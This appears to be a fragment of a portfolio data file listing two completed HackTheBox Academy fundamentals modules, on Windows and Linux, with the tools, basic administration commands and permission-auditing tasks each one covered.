  {
    id: "windows-fundamentals",
    title: "Windows Fundamentals",
    platform: "HackTheBox",
    category: "Systems & Fundamentals",
    date: "2026-09-25",
    achievementUrl: "https://academy.hackthebox.com/achievement/2464323/49",
    pdfUrl: "https://drive.google.com/file/d/1_dOGtoGoNX793j3pqOfIK72BSYYr11WJ/view?usp=drive_link",
    summary:
      "Audited Windows OS architecture, filesystem hierarchy, NTFS vs. SMB share permissions, Registry hives, services, WMI, and PowerShell administration.",
    tools: ["PowerShell", "xfreerdp", "Nmap", "icacls", "reg.exe", "WMI / CIM"],
    techniques: [
      "Remote Desktop (RDP) Access",
      "NTFS & SMB Share ACL Auditing",
      "Registry Policy Modification (reg.exe)",
      "WMI/PowerShell SID & Service Enumeration",
    ],
    keyFindings: [
      {
        task: "Remote Access & Enumeration",
        objective:
          "Connect to remote Windows hosts and audit permissions and policies.",
        payload: "nmap -Pn <target> && xfreerdp / icacls / net share",
        result:
          "Audited DACLs, mapped SMB shares, resolved SIDs via WMI/PowerShell, and verified UAC Registry policies (EnableLUA).",
      },
      {
        task: "Skills Assessment - Least Privilege",
        objective:
          "Configure NTFS and Share ACLs for local users and security groups.",
        payload: "icacls & PowerShell ACL configuration",
        result:
          "Enforced least-privilege access controls across shared directories.",
      },
    ],
    challengesAndResolutions: [
      "Bypassed default ICMP firewall drops during host discovery by scanning with Nmap -Pn before initiating xfreerdp sessions.",
    ],
  },
  {
    id: "linux-fundamentals",
    title: "Linux Fundamentals",
    platform: "HackTheBox",
    category: "Systems & Fundamentals",
    date: "2026-09-22",
    achievementUrl: "https://academy.hackthebox.com/achievement/2464323/18",
    pdfUrl: "",
    summary:
      "Hands-on exploration of Linux architecture, filesystem navigation, stream redirection, text filtering, user/service administration, and network/firewall hardening.",
    tools: ["Bash", "SSH", "OpenVPN", "systemd", "cURL", "grep/find/ss"],
    techniques: [
      "SSH Enumeration & Filesystem Navigation",
      "Unix Text Filtering & Piping",
      "User & systemd Service Management",
      "Network & OpenVPN Troubleshooting",
    ],
    keyFindings: [
      {
        task: "System & Log Auditing",
        objective:
          "Enumerate system state, hidden files, packages, and listening sockets over SSH.",
        payload: "find / grep / sort / wc / awk / sed / ss",
        result:
          "Chained core Unix utilities to inspect logs, inodes, kernel versions, and active network interfaces.",
      },
      {
        task: "Service & Transfer Setup",
        objective:
          "Manage accounts, systemd units, and ad-hoc HTTP delivery servers.",
        payload: "useradd / usermod / systemctl / PHP & npm servers",
        result:
          "Configured user permissions and lightweight file transfer listeners.",
      },
    ],
    challengesAndResolutions: [
      "Troubleshot OpenVPN TUNSETIFF permissions and switched cleanly between Academy and Labs routing profiles.",
    ],
  },
];
